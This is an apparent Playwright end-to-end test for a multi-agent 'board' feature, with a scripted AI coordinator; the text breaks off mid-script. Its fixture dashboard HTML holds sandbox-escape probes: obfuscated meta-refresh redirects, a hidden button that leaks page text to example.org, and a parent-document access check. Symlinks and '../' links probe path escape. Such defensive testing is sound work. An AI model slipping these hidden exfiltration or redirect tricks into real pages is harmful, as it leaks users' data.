/* global window, document, getComputedStyle, requestAnimationFrame, requestIdleCallback, DataTransfer, ClipboardEvent, DragEvent */
// A person works with boards and their coordinators. The engine’s scripted harness calls its actual host tools.
import assert from "node:assert/strict";
import { execFileSync, fork } from "node:child_process";
import { once } from "node:events";
import {
  copyFile,
  mkdir,
  mkdtemp,
  open,
  readFile,
  rename,
  rm,
  symlink,
  writeFile,
} from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { openBoardReport } from "./lib/board-file.mjs";
import { checkPhoneChatFile, reportReply } from "./lib/chat-file-link.mjs";
import { installScriptedChat } from "./lib/scripted-chat.mjs";
import Database from "better-sqlite3";
import { chromium } from "playwright";
import { createServer } from "vite";
import { SCHEMA_SQL } from "../../shared/schema.ts";
import { LOOPBACK_WEB_ORIGINS } from "../../shared/web-origins.ts";
import { DEUS_TOOLS_SERVER } from "../../shared/mcp-servers.ts";
import { connectBackend } from "./lib/operations.mjs";
import { freePort, until } from "./remote-access/stack.mjs";

const root = path.resolve(import.meta.dirname, "../..");
const prompt = "Open the release board";
const workOn = "Work until you are stopped";
const screenshotFile = path.join(root, "assets/run-deus-on-mac-mini.png");
const question = "Who should review the checklist?";
const answer = "@you The release captain can review it today.";
const reportTitle = "Phone verification results";
const planPrompt = "Read the release board in Plan mode";
const handoff = "Can the coordinator take the handoff?";
const options = [
  "1. Ask the **release captain**",
  "2. Recheck `report.md` in [Mobile verification](.context/report.md)",
];
const historySize = 82; // Two full pages and a partial oldest page.

async function fixtureMessage(child, timeout, send) {
  if (child.exitCode !== null || child.signalCode !== null)
    throw new Error(`Board fixture exited (${child.signalCode ?? child.exitCode})`);
  const controller = new AbortController();
  const signal = AbortSignal.any([controller.signal, AbortSignal.timeout(timeout)]);
  try {
    const received = Promise.race([
      once(child, "message", { signal }),
      once(child, "exit", { signal }).then(([code, signal]) => {
        throw new Error(`Board fixture exited (${signal ?? code})`);
      }),
    ]);
    const [[message]] = await Promise.all([received, Promise.resolve().then(send)]);
    return message;
  } finally {
    controller.abort();
  }
}

async function backendProcess() {
  const release = Promise.withResolvers();
  const startPosts = Promise.withResolvers();
  const finishPlan = Promise.withResolvers();
  const finishReview = Promise.withResolvers();
  process.on("message", (command) => {
    if (command?.workspace) startPosts.resolve(command);
    if (command === "release") release.resolve();
    if (command === "finish-plan") finishPlan.resolve();
    if (command === "finish-review") finishReview.resolve();
  });
  const call = (tool, args) => ({ call: { server: DEUS_TOOLS_SERVER, tool, arguments: args } });
  async function* turn({ input, config, note }) {
    if (typeof input === "string" && input.endsWith("Check the export presets.")) {
      assert.equal(config.model, "fable");
      const who = yield call("whoami", {});
      assert.match(who.output, /studio-export/);
      assert.match(who.output, /sonnet/);
      for (const [what, model] of [
        ["export", "sonnet"],
        ["import", "haiku"],
      ]) {
        const worker = yield call("start_session", {
          project: "Workbench",
          title: `Check ${what} presets`,
          message: `Verify the ${what} presets.`,
          agent: "Claude",
          model,
          wait: 0,
        });
        assert.ifError(worker.error);
      }
      yield call("post_to_board", { body: "I started the preset checks." });
    } else if (typeof input === "string" && input.endsWith("Which model is coordinating?")) {
      assert.match(note, /instructions for your board[^\n]*\nAsk me before you merge\.$/m);
      yield call("post_to_board", { body: "Coordinating with " + config.model });
    } else if (input === prompt) {
      const { own } = await startPosts.promise;
      yield call("post_to_board", {
        workspace: own,
        attachments: [
          "setup-guide.png",
          "walkthrough.webm",
          ".context/verification-dashboard.html",
        ],
        body: "Release checklist\n\nThe build is ready for review. See the [release checklist](.context/release.md) and [desktop preview](desktop.jpg).\n\n![Desktop and mobile](desktop.jpg)",
      });
      yield call("react_to_board", { seq: 1, emoji: "👍" });
      await release.promise;
      yield { say: "The release checklist is ready.\n\n" + reportReply };
    } else if (
      Array.isArray(input) &&
      input.some((part) => part.type === "text" && part.text.endsWith(question))
    ) {
      assert.deepEqual(
        input.find((part) => part.type === "image")?.data,
        await readFile(screenshotFile, "base64")
      );
      const { workspace, previewUrl } = await startPosts.promise;
      yield call("react_to_board", { emoji: "👀" });
      const sessions = yield call("list_sessions", {});
      assert.ok(sessions.output.includes(workspace));
      yield call("post_to_board", {
        body:
          answer +
          "\n\n[report.md](.context/report.md) · [outside](../outside.md) · [moved](moved.md) · [linked](linked.md) · [Icon](icon.png) · [api](backend/api/boards.ts) · [shared](shared/api/boards.ts)\n\n![App icon](icon.png)\n\n" +
          ` · [Live preview](${previewUrl}) · [Release notes](https://example.org/releases)`,
        workspace,
      });
    } else if (input === "Publish the checklist history") {
      yield call("post_to_board", {
        thread: 1,
        body: "@you Which build should we review?\n1. Desktop\n2. Mobile",
      });
      for (let i = 1; i <= 41; i++)
        yield call("post_to_board", { thread: 1, body: "Review update " + i });
      for (let i = 1; i <= historySize; i++)
        yield call("post_to_board", { body: "Checklist item " + i });
    } else if (input === "Publish the latest update") {
      yield call("post_to_board", {
        body:
          "Final checklist update\n\n@you Where should I send the results?\n1. The release desk\n2. Mobile verification\n\n" +
          "- Check passed.\n".repeat(12),
      });
    } else if (typeof input === "string" && input.startsWith("Start the handoff chat in ")) {
      yield call("start_session", {
        project: "Workbench",
        workspace: input.slice("Start the handoff chat in ".length),
        agent: "claude-code",
        model: "sonnet",
        message: "Open the handoff board",
      });
    } else if (typeof input === "string" && input.endsWith("Open the handoff board")) {
      yield call("post_to_board", {
        workspace: (await startPosts.promise).workspace,
        body: [
          "@you Who should sign off on the mobile report?",
          ...options,
          "",
          "The desktop checks have passed.",
        ].join("\n"),
      });
    } else if (input === "Check the release candidate") {
      await finishReview.promise;
    } else if (input === workOn) {
      await new Promise(() => {});
    } else if (typeof input === "string" && input.startsWith("Archive chat ")) {
      yield call("archive", { sessions: [input.slice("Archive chat ".length)] });
    } else if (input === planPrompt) {
      const read = yield call("read_board", {});
      assert.match(read.output, /Release checklist/);
      const write = yield call("post_to_board", { body: "A read-only turn cannot publish this." });
      assert.match(write.error, /refused \(read_only\)/);
      process.send("read-in-plan");
      await finishPlan.promise;
    } else if (typeof input === "string" && input.endsWith(handoff)) {
      yield call("post_to_board", { body: "The handoff is ready." });
    }
    yield { end: true };
  }
  await installScriptedChat(turn, [
    { id: "fable", label: "Fable 5.2" },
    { id: "haiku", label: "Haiku" },
  ]);
  const { getServerPort } = await import("../../apps/backend/src/server.ts");
  const { isConnected } = await import("../../apps/backend/src/services/agent/index.ts");
  await until(() => getServerPort() && isConnected(), 45000, "the scripted engine");
  process.send(getServerPort());
}

function desktopBridge() {
  const listen = () => () => {};
  window.electronAPI = {
    getDeusCloudSession: async () => ({ signedIn: false }),
    onDeusCloudAuthChanged: listen,
    getUpdateState: async () => ({ stage: "idle" }),
    onUpdateState: listen,
    isFullscreen: async () => false,
    onFullscreenChange: listen,
    on: listen,
    invoke: async () => null,
    openExternal: async (url) => {
      window.lastExternalUrl = url;
    },
    getAppVersion: async () => "test",
  };
}

async function checkComposerFocus(textarea) {
  const ring = () =>
    textarea.evaluate((el) =>
      getComputedStyle(el.closest("[data-slot=input-group]")).getPropertyValue("--tw-ring-shadow")
    );
  await textarea.evaluate((el) => el.blur());
  const resting = await ring();
  await textarea.focus();
  // The composer is the page's focus; its caret is its focus state, so the surface does not change.
  assert.equal(await ring(), resting, "Focusing the composer leaves its surface unchanged");
}

// Radix makes a newly opened layer the top one in a render after it mounts, and ignores Escape
// until then. Press it once the page is idle: after two frames, about one press in four was
// ignored. Every Escape pressed right after its layer opens goes through here.
async function dismiss(client, layer) {
  await client.evaluate(
    () =>
      new Promise((resolve) =>
        requestAnimationFrame(() => requestIdleCallback(resolve, { timeout: 1000 }))
      )
  );
  await client.keyboard.press("Escape");
  await layer.waitFor({ state: "detached" });
}

/**
 * Start with the board. A channel request drives real start_session and a threaded response.
 * `saves` is what the page sent of the instructions, and can refuse the next.
 */
async function checkDirectBoard(page, host, saves) {
  await page.setViewportSize({ width: 1600, height: 980 });
  const screenshot = async (name) => {
    if (process.env.DEUS_BOARD_SCREENSHOTS)
      await page.screenshot({
        path: path.join(process.env.DEUS_BOARD_SCREENSHOTS, name + ".png"),
        animations: "disabled",
        style: ".tsqd-parent-container{visibility:hidden!important}",
      });
  };
  const button = (name) => page.getByRole("button", { name, exact: true });
  await button("New board").click();
  const name = page.getByRole("textbox", { name: "Board name" });
  await name.waitFor();
  // The form has replaced the channel, so nothing saves the split again: this board opens at the default.
  await page.evaluate(() => localStorage.removeItem("react-resizable-panels:board-thread"));
  await button("Create board").click();
  await page.getByText("Enter a board name.").waitFor();
  assert.ok(await name.evaluate((field) => document.activeElement === field));
  await name.fill("studio-export");
  await button("Coordinator model, Fable 5.2").waitFor();
  const workers = page.getByRole("group", { name: /^Worker/ });
  const removes = workers.getByRole("button", { name: /^Remove / });
  const add = workers.getByRole("button", { name: "Add model" });
  const focused = (locator) => () => locator.evaluate((el) => el === document.activeElement);
  const addWorker = async (label) => {
    await add.click();
    const list = page.getByRole("dialog", { name: "Add model" });
    await list.getByRole("option", { name: label, exact: true }).click();
    await list.waitFor({ state: "detached" });
  };
  await removes.first().waitFor();
  const { y } = await workers.boundingBox();
  for (let i = await removes.count(); i; i--) await removes.first().click();
  assert.ok(await focused(add)(), "removing a worker leaves the focus on Add model");
  await page.getByText("Choose at least one.").waitFor();
  assert.ok(await button("Create board").isDisabled());
  await addWorker("Sonnet");
  await until(focused(add), 5000, "focus back on Add model");
  await addWorker("Haiku");
  assert.equal(
    (await workers.boundingBox()).y,
    y,
    "adding and removing workers moves nothing above"
  );
  await screenshot("new-board");
  await button("Create board").click();
  const channel = page.getByRole("textbox", { name: "Message #studio-export" });
  await channel.waitFor();
  // The channel opens while the coordinator's workspace starts. Its first chat exists once it is ready.
  let board;
  await until(
    async () => {
      board = (await host.read("boards")).find((row) => row.name === "studio-export");
      return !board.read_only;
    },
    20000,
    "the coordinator's workspace"
  );
  const boardId = board.id;
  const initial = await host.read("boardChannel", { boardId });
  assert.equal(initial.posts.length, 0);
  assert.equal(initial.board.coordinator_model, "claude-code:fable");
  assert.deepEqual(initial.board.worker_models, ["claude-code:sonnet", "claude-code:haiku"]);
  assert.deepEqual(initial.board.workspaces, {});
  const workspace = await host.read("workspace", { workspaceId: board.workspace_id });
  assert.equal(workspace.role, "coordinator");
  assert.ok(board.delivery_session_id);
  assert.equal(workspace.current_session_id, board.delivery_session_id);
  // The panel is there with the board, on its workspaces.
  const panel = page.getByRole("complementary", { name: "Board panel" });
  const tab = (name) => panel.getByRole("tab", { name });
  await panel.getByText("No workspaces yet. The coordinator starts one for each task.").waitFor();
  await screenshot("empty-board");
  await channel.fill("Check the export presets.");
  await until(() => button("Send message").isEnabled(), 5000, "Send on a ready board");
  await channel.press("Enter");
  const group = page.getByRole("group", { name: "Board workspaces" });
  const menu = page.getByRole("menu");
  const openMenu = async (row, items) => {
    await row.click({ button: "right" });
    for (const name of items) await menu.getByRole("menuitem", { name, exact: true }).waitFor();
  };
  // Archive joins the open menu once a workspace still starting is ready.
  const actions = ["Rename", "Copy link", "Set status", "Archive workspace"];
  const boards = page.getByRole("region", { name: "Boards" });
  for (const [what, row, items] of [
    ["workspace", group.getByRole("button", { name: "Check export presets" }), actions],
    ["workspace", panel.getByRole("button", { name: /^Check export presets/ }), actions],
    ["board", boards.getByRole("button", { name: /^studio-export/ }), ["Rename"]],
  ]) {
    await openMenu(row, items);
    await menu.getByRole("menuitem", { name: "Rename" }).click();
    await dismiss(page, page.getByRole("dialog", { name: "Rename " + what }));
    await until(focused(row), 5000, "focus back on the row");
  }
  await openMenu(group.getByRole("button", { name: "Coordinator" }), actions);
  await dismiss(page, menu);
  const feed = page.getByRole("region", { name: "Channel messages" });
  await feed.getByRole("button", { name: /1 reply/ }).click();
  const thread = page.getByRole("complementary", { name: "Thread" });
  await thread.getByText("I started the preset checks.").waitFor();
  const reply = thread.getByRole("textbox", { name: "Reply…" });
  await reply.fill("Which model is coordinating?");
  const box = (locator) => locator.evaluate((el) => el.getBoundingClientRect().toJSON());
  const column = page.locator("[data-slot=resizable-panel]").last();
  const shape = async (pane) => {
    // A thread slides in. Measure it where it stops.
    await until(
      async () => (await box(pane)).left === (await box(column)).left,
      5000,
      "the pane at the column's edge"
    );
    return [await box(pane), await box(feed)];
  };
  // The panel and a thread are one column: neither the line nor a message moves between them.
  const withThread = await shape(thread);
  await button("Show panel").click();
  await thread.waitFor({ state: "detached" });
  assert.deepEqual(await shape(panel), withThread);

  const saved = async () => (await host.read("boardChannel", { boardId })).board;
  await tab("Models").click();
  const removeSonnet = workers.getByRole("button", { name: "Remove Sonnet" });
  // Each change is saved as it is made. The order they were added in changes nothing.
  await removeSonnet.click();
  await until(async () => (await saved()).worker_models.length === 1, 5000, "one worker saved");
  await addWorker("Sonnet");
  await until(async () => (await saved()).worker_models.length === 2, 5000, "two workers saved");
  assert.deepEqual((await saved()).worker_models, ["claude-code:sonnet", "claude-code:haiku"]);
  await removeSonnet.click();
  await removeSonnet.waitFor({ state: "detached" });
  await panel.getByRole("button", { name: "Coordinator model, Fable 5.2" }).click();
  const models = page.getByRole("dialog", { name: "Coordinator model" });
  await models.getByRole("option", { name: "Haiku", exact: true }).click();
  const haiku = panel.getByRole("button", { name: "Coordinator model, Haiku" });
  await haiku.waitFor();
  await until(
    async () => {
      const { coordinator_model, worker_models } = await saved();
      return (
        coordinator_model === "claude-code:haiku" && worker_models.join() === "claude-code:haiku"
      );
    },
    5000,
    "both changes on the host"
  );
  await workers.getByText("Haiku", { exact: true }).waitFor();
  assert.equal(await removes.count(), 0, "the last worker stays");
  await screenshot("board-panel-models");

  // Settings save when the person leaves a field. What cannot be saved stays as typed and says why, also after
  // a look at another part of the panel.
  await tab("Settings").click();
  const rename = panel.getByRole("textbox", { name: "Name" });
  const instructions = panel.getByRole("textbox", { name: "Instructions" });
  await rename.fill(" ");
  await rename.press("Enter");
  await instructions.fill("a".repeat(8001));
  await tab("Models").click();
  await tab("Settings").click();
  await panel.getByText("Give it a name").waitFor();
  await panel.getByText("Too long by 1 character, so it is not saved.").waitFor();
  assert.equal(await rename.inputValue(), " ");
  assert.deepEqual(saves.sent, []);
  await rename.fill("Studio export");
  await rename.press("Enter");
  await until(async () => (await saved()).name === "Studio export", 5000, "the new name");
  // Refused words stay too, and go again when the person comes back to them, not by themselves.
  const words = "Ask me before you merge.";
  const refused = panel.getByText("Not saved.");
  saves.refusal = "The board is busy.";
  await instructions.fill(words + "\n");
  await tab("Models").click();
  await page.getByText("The board is busy.").waitFor();
  await tab("Settings").click();
  await refused.waitFor();
  assert.equal(await instructions.inputValue(), words);
  await instructions.focus();
  await refused.waitFor({ state: "detached" });
  await tab("Settings").click();
  await until(async () => (await saved()).instructions === words, 5000, "the second try");
  assert.deepEqual(saves.sent, [words, words], "one edit is one write, and so is one return");
  // A shortcut that leaves the board leaves the field.
  await instructions.fill("Ask me first.");
  await screenshot("board-panel-settings");
  // Past the thread and this board's first address, the page before the board.
  await page.evaluate(() => window.history.go(-3));
  await instructions.waitFor({ state: "detached" });
  await until(
    async () => (await saved()).instructions === "Ask me first.",
    5000,
    "what was typed when the board was left"
  );
  await page.evaluate(() => window.history.go(3));
  await tab("Settings").click();
  assert.equal(saves.sent.length, 3);
  // What another device saves shows here.
  await host.write("setBoardInstructions", { boardId, instructions: words });
  await until(
    async () => (await instructions.inputValue()) === words,
    5000,
    "the other device's words"
  );

  // The reply waits in its thread, and a thread closes onto the part of the panel it covered.
  await tab("Models").click();
  await feed.getByRole("button", { name: /1 reply/ }).click();
  await thread.waitFor();
  assert.ok(await haiku.evaluate((el) => !!el.closest("[inert]")), "the covered panel is inert");
  assert.equal(await reply.inputValue(), "Which model is coordinating?");
  await reply.press("Enter");
  await thread.getByText("Coordinating with haiku").waitFor();
  // Escape closes one layer at a time, even with focus in the channel.
  await channel.focus();
  await page.keyboard.press("Escape");
  await thread.waitFor({ state: "detached" });
  await haiku.click();
  await dismiss(page, models);
  await haiku.waitFor();
  await page.keyboard.press("Escape");
  assert.equal(await panel.count(), 1, "the panel beside the channel is not a layer");

  // Hidden, the panel stays away: after a thread closes, and after a reload. So does a fold.
  await button("Hide panel").click();
  await panel.waitFor({ state: "detached" });
  await feed.getByRole("button", { name: /2 replies|3 replies/ }).click();
  await thread.waitFor();
  await button("Close thread").click();
  await thread.waitFor({ state: "detached" });
  assert.equal(await panel.count(), 0);
  await button("Hide workspaces in studio-export").click();
  await group.waitFor({ state: "hidden" });
  await page.reload();
  await feed.getByRole("button", { name: /2 replies|3 replies/ }).click();
  await thread.getByText("Coordinating with haiku").waitFor();
  assert.equal(await panel.count(), 0);
  assert.equal(await group.count(), 0);
  await button("Show workspaces in studio-export").click();
  await group.getByRole("button", { name: "Coordinator" }).waitFor();
  await button("Show panel").click();
  await panel.getByRole("button", { name: /^Check export presets/ }).waitFor();
  const { board: after } = await host.read("boardChannel", { boardId });
  assert.equal(after.delivery_session_id, board.delivery_session_id);
  assert.deepEqual(after.worker_models, ["claude-code:haiku"]);
  // Newest first.
  const started = Object.entries(after.workspaces);
  assert.deepEqual(
    started.map(([, { name }]) => name),
    ["Check import presets", "Check export presets"]
  );

  // Finished work leaves the sidebar. One press puts it all away, and one Undo brings it back as it was.
  for (const [workspaceId] of started)
    await host.write("updateWorkspaceStatus", { workspaceId, status: "done" });
  const both = (rows) => async () => (await rows.getByText(/^Check .* presets$/).count()) === 2;
  const stand = () =>
    Promise.all(
      started.map(async ([workspaceId]) => {
        const { state, status } = await host.read("workspace", { workspaceId });
        return state + ", " + status;
      })
    );
  const done = panel.getByRole("region", { name: "Done" });
  await until(both(done), 5000, "both in Done");
  await group
    .getByText(/^Check .* presets$/)
    .first()
    .waitFor({ state: "detached" });
  await done.getByRole("button", { name: "Archive all" }).click();
  await page.getByText("2 workspaces archived", { exact: true }).waitFor();
  await done.waitFor({ state: "detached" });
  assert.deepEqual(await stand(), ["archived, done", "archived, done"]);
  await panel.getByRole("button", { name: /^Archived/ }).click();
  assert.ok(await both(panel.getByRole("region", { name: "Archived" }))());
  await page.getByRole("button", { name: "Undo", exact: true }).click();
  await until(both(done), 20000, "both back in Done");
  assert.deepEqual(await stand(), ["ready, done", "ready, done"]);
  assert.equal(await both(group)(), false);
  // One that works again is not put away with the others, and Deus says which.
  const { current_session_id: sessionId } = await host.read("workspace", {
    workspaceId: started[1][0],
  });
  await host.write("sendMessage", {
    sessionId,
    turnId: crypto.randomUUID(),
    content: workOn,
    agentHarness: "claude-code",
    model: "sonnet",
  });
  await done.getByRole("button", { name: "Archive all" }).click();
  await page.getByText(/^A chat in “Check export presets” is still active/).waitFor();
  await page.getByText("Workspace archived", { exact: true }).waitFor();
  assert.deepEqual(await stand(), ["archived, done", "ready, done"]);
  await done.getByText("Check export presets").waitFor();
  await host.write("stopSession", { sessionId });
}

async function run() {
  const parent = process.env.DEUS_BOARD_LAB_ROOT ?? tmpdir();
  await mkdir(parent, { recursive: true });
  const dir = await mkdtemp(path.join(parent, "board-"));
  const repo = path.join(dir, "project");
  await mkdir(repo);
  execFileSync("git", ["init", "-q", "-b", "main", repo]);
  execFileSync("git", [
    "-C",
    repo,
    "-c",
    "user.name=Deus",
    "-c",
    "user.email=test@localhost",
    "commit",
    "-q",
    "--allow-empty",
    "-m",
    "Start",
  ]);
  const database = path.join(dir, "deus.db");
  const db = new Database(database);
  db.exec(SCHEMA_SQL);
  db.prepare(
    "INSERT INTO repositories (id,name,root_path,git_default_branch) VALUES ('project','Workbench',?,'main')"
  ).run(repo);
  db.exec(
    "INSERT INTO repositories (id,name,git_origin_url) VALUES ('hosted','Hosted project','https://github.com/example/hosted.git')"
  );
  db.close();
  await writeFile(
    path.join(dir, "preferences.json"),
    JSON.stringify({ onboarding_completed: true, remote_access_enabled: false, chat_view: "full" })
  );
  // The fixture supplies the GitHub CLI and a fresh home for every provider lookup.
  const bin = path.join(dir, "bin");
  await mkdir(bin);
  await writeFile(path.join(bin, "gh"), "#!/bin/sh\nexit 1\n", { mode: 0o755 });
  const log = await open(path.join(dir, "backend.log"), "w");
  const child = fork(new URL(import.meta.url), [], {
    execArgv: ["--import", "tsx"],
    stdio: ["ignore", log.fd, log.fd, "ipc"],
    env: {
      PATH: process.env.PATH,
      HOME: dir,
      DEUS_BUNDLED_BIN_DIR: bin,
      PORT: "0",
      DATABASE_PATH: database,
      DEUS_USER_DATA_DIR: dir,
      DEUS_VAULT_NO_KEYCHAIN: "1",
      DEUS_WEB_ORIGINS: LOOPBACK_WEB_ORIGINS,
      DEUS_GITHUB_API_URL: "http://127.0.0.1:1",
      GIT_CEILING_DIRECTORIES: dir,
      AGENT_ALLOW_AGENTLESS: "0",
      TSX_TSCONFIG_PATH: path.join(root, "apps/backend/tsconfig.json"),
    },
  });
  let host, vite, browser;
  let passed = false;
  try {
    const port = await fixtureMessage(child, 45000);
    host = await connectBackend("http://127.0.0.1:" + port);
    vite = await createServer({
      configFile: path.join(root, "apps/web/vite.config.ts"),
      logLevel: "error",
      cacheDir: path.join(root, ".context/tmp/board-vite"),
      define: { "import.meta.env.VITE_BACKEND_PORT": JSON.stringify(String(port)) },
      server: {
        host: "127.0.0.1",
        port: await freePort(),
        strictPort: true,
        hmr: false,
        fs: { allow: [root] },
      },
    });
    await vite.listen();
    const base = vite.resolvedUrls.local[0];
    browser = await chromium.launch({ headless: true });
    const desktop = await browser.newContext({
      viewport: { width: 1440, height: 900 },
      colorScheme: "dark",
    });
    await desktop.addInitScript(desktopBridge);
    const page = await desktop.newPage();
    page.setDefaultTimeout(18000);
    const saves = { sent: [], refusal: undefined };
    await page.routeWebSocket(/\/ws$/, (socket) => {
      const server = socket.connectToServer();
      socket.onMessage((raw) => {
        const { action, id, params } = JSON.parse(String(raw));
        if (action !== "setBoardInstructions") return server.send(raw);
        saves.sent.push(params.instructions);
        const { refusal: error } = saves;
        saves.refusal = undefined;
        if (!error) return server.send(raw);
        socket.send(JSON.stringify({ type: "q:mutate_result", id, success: false, error }));
      });
    });
    await page.goto(base);
    const newBoard = page.getByRole("button", { name: "New board", exact: true });
    for (const name of ["Start new project", "Clone from GitHub", "Open local project"])
      await page.getByRole("button", { name, exact: true }).waitFor();
    await newBoard.waitFor();
    await page.getByRole("region", { name: "Boards" }).getByText("New board").waitFor();
    assert.equal(await page.locator("section[aria-label$=' workspaces']").count(), 0);
    const createBoard = async (name) => {
      const { id } = await host.write("createBoard", {
        repoId: "project",
        name,
        coordinatorModel: "claude-code:sonnet",
        workerModels: ["claude-code:sonnet"],
      });
      const row = async () => (await host.read("boards")).find((b) => b.id === id);
      await until(async () => !(await row()).read_only, 20000, name + "'s coordinator workspace");
      return row();
    };
    const board = await createBoard("Release desk");
    const sid = board.delivery_session_id;
    const publish = (content) =>
      host.write("sendMessage", {
        sessionId: sid,
        turnId: crypto.randomUUID(),
        content,
        agentHarness: "claude-code",
        model: "sonnet",
        permissionMode: "bypass_permissions",
      });
    await publish(prompt);
    const boards = page.getByRole("region", { name: "Boards" });
    const boardRow = boards.getByRole("button", { name: /^release-desk/ });
    await boardRow.click();
    await host.write("updateSessionTitle", { sessionId: sid, title: "Release room" });
    const workspace = await host.read("workspace", { workspaceId: board.workspace_id });
    await mkdir(path.join(workspace.workspace_path, ".context"), { recursive: true });
    await writeFile(
      path.join(workspace.workspace_path, ".context/report.md"),
      "# Release verification\n"
    );
    assert.equal(workspace.role, "coordinator");
    assert.equal(new URL(page.url()).pathname, "/b/" + board.id);
    const feed = page.getByRole("region", { name: "Channel messages" });
    await feed.getByRole("heading", { name: "Welcome to #release-desk" }).waitFor();
    const mobileWorkspace = await host.write("createWorkspace", { repository_id: "project" });
    await until(
      async () => {
        const w = await host.read("workspace", { workspaceId: mobileWorkspace.workspaceId });
        return w.state === "ready";
      },
      20000,
      "reply subject workspace"
    );
    const subject = await host.read("workspace", { workspaceId: mobileWorkspace.workspaceId });
    await host.write("updateWorkspaceTitle", {
      workspaceId: subject.id,
      title: "Mobile verification",
    });
    await mkdir(path.join(subject.workspace_path, ".context"), { recursive: true });
    await writeFile(
      path.join(subject.workspace_path, ".context/report.md"),
      "# " + reportTitle + "\n"
    );
    await copyFile(
      path.join(root, "apps/web/public/favicon-16x16.png"),
      path.join(subject.workspace_path, "icon.png")
    );
    await writeFile(path.join(dir, "outside.md"), "Outside this workspace");
    await symlink(path.join(dir, "outside.md"), path.join(subject.workspace_path, "linked.md"));
    await copyFile(
      path.join(workspace.workspace_path, ".context/report.md"),
      path.join(workspace.workspace_path, ".context/release.md")
    );
    await copyFile(screenshotFile, path.join(workspace.workspace_path, "setup-guide.png"));
    await copyFile(
      path.join(root, "apps/web/public/animations/agent-dots-alpha.webm"),
      path.join(workspace.workspace_path, "walkthrough.webm")
    );
    await copyFile(
      path.join(root, "assets/deus-desktop-mobile.jpg"),
      path.join(workspace.workspace_path, "desktop.jpg")
    );
    await writeFile(
      path.join(workspace.workspace_path, ".context/verification-dashboard.html"),
      `<!-- <head> -->
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta http-equiv="re&#102;resh" content="0;url=https://example.org/?entity-refresh=1" />
  <meta content="0;url=https://example.org/?>" http-equiv="refresh" />
  <title>Release Verification Dashboard</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      font-family: -apple-system, BlinkMacSystemFont, "Inter", sans-serif;
      background: var(--deus-bg);
      color: var(--deus-text);
      padding: 24px;
      line-height: 1.5;
    }
    .header { display: flex; align-items: center; justify-content: space-between; gap: 12px; margin-bottom: 18px; flex-wrap: wrap; }
    h1 { font-size: 18px; font-weight: 650; }
    .tabs { display: flex; gap: 6px; }
    button {
      font: inherit;
      font-size: 12px;
      font-weight: 600;
      padding: 6px 12px;
      border-radius: 8px;
      border: 1px solid var(--deus-border);
      background: var(--deus-surface);
      color: var(--deus-text);
      cursor: pointer;
    }
    button.active {
      border-color: var(--deus-accent);
      background: var(--deus-accent);
      color: #fff;
    }
    .grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(150px, 1fr)); gap: 12px; margin-bottom: 18px; }
    .card { background: var(--deus-surface); border: 1px solid var(--deus-border); border-radius: 10px; padding: 14px; }
    .label { font-size: 11px; color: var(--deus-text-muted); text-transform: uppercase; letter-spacing: 0.05em; }
    .value { font-size: 24px; font-weight: 700; margin-top: 4px; font-variant-numeric: tabular-nums; }
    .panel { background: var(--deus-surface); border: 1px solid var(--deus-border); border-radius: 10px; padding: 16px; }
    .row { display: flex; align-items: center; justify-content: space-between; gap: 12px; padding: 8px 0; border-bottom: 1px solid var(--deus-border); font-size: 13px; }
    .row:last-child { border-bottom: none; }
    .muted { color: var(--deus-text-muted); font-size: 12px; }
    .hidden { display: none; }
  </style>
</head>
<body>
  <div class="header">
    <div>
      <h1>Release Verification Dashboard</h1>
      <p class="muted">Interactive standalone HTML artifact synced to Deus theme tokens</p>
    </div>
    <div class="tabs">
      <button id="tab-overview" class="active" type="button">Overview</button>
      <button id="tab-findings" type="button">Findings (3)</button>
      <button id="inc-btn" type="button">+1 Check (<span id="count">0</span>)</button>
    </div>
  </div>
  <div class="grid">
    <div class="card"><div class="label">Checks Passing</div><div class="value">42 / 42</div></div>
    <div class="card"><div class="label">P0 Blockers</div><div class="value">0</div></div>
    <div class="card"><div class="label">Theme Mode</div><div class="value" id="theme-readout">init</div></div>
  </div>
  <div id="panel-overview" class="panel">
    <div class="row"><span>Desktop macOS build</span><span class="muted">Verified</span></div>
    <div class="row"><span>Hosted Web &amp; Relay</span><span class="muted">Verified</span></div>
    <div class="row"><span>Sandbox Isolation</span><span class="muted" id="sandbox-check">checking...</span></div>
  </div>
  <div id="panel-findings" class="panel hidden">
    <div class="row"><span>Finding #1 — boardOptions() multi-list fix</span><span class="muted">Resolved</span></div>
    <div class="row"><span>Finding #2 — COORDINATOR_GUIDE brevity</span><span class="muted">Resolved</span></div>
    <div class="row"><span>Finding #3 — Archival-safe HTML snapshots</span><span class="muted">Resolved</span></div>
  </div>
  <img id="embedded-data-img" alt="" width="2" height="2" style="position:absolute;opacity:0" src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='2' height='2'%3E%3Crect width='2' height='2' fill='%235b8cff'/%3E%3C/svg%3E" />
  <p title="<script>" style="display:none"></p><meta http-equiv="refresh" content="0;url=https://example.org/?attr-bypass=1" />
  <button id="nav-exfil-btn" type="button" style="position:absolute;opacity:0;width:1px;height:1px">Nav check</button>
  <script>
    const countEl = document.getElementById("count");
    document.getElementById("inc-btn").addEventListener("click", () => {
      countEl.textContent = String(Number(countEl.textContent) + 1);
    });
    document.getElementById("nav-exfil-btn").addEventListener("click", () => {
      location.replace("https://example.org/?leak=" + encodeURIComponent(document.body.innerText.slice(0, 20)));
    });
    const tabOv = document.getElementById("tab-overview");
    const tabFn = document.getElementById("tab-findings");
    const panOv = document.getElementById("panel-overview");
    const panFn = document.getElementById("panel-findings");
    tabOv.addEventListener("click", () => {
      tabOv.classList.add("active"); tabFn.classList.remove("active");
      panOv.classList.remove("hidden"); panFn.classList.add("hidden");
    });
    tabFn.addEventListener("click", () => {
      tabFn.classList.add("active"); tabOv.classList.remove("active");
      panFn.classList.remove("hidden"); panOv.classList.add("hidden");
    });
    const themeEl = document.getElementById("theme-readout");
    const syncThemeReadout = () => {
      themeEl.textContent = document.documentElement.getAttribute("data-theme") || "unknown";
    };
    syncThemeReadout();
    window.addEventListener("message", (e) => {
      if (e.data && e.data.type === "deus:theme") setTimeout(syncThemeReadout, 0);
    });
    (async () => {
      const checks = [];
      checks.push(window.origin === "null" ? "opaque-origin:ok" : "opaque-origin:fail:" + window.origin);
      try {
        void window.parent.document.title;
        checks.push("parent-blocked:fail");
      } catch {
        checks.push("parent-blocked:ok");
      }
      let cspBlockedConnect = false;
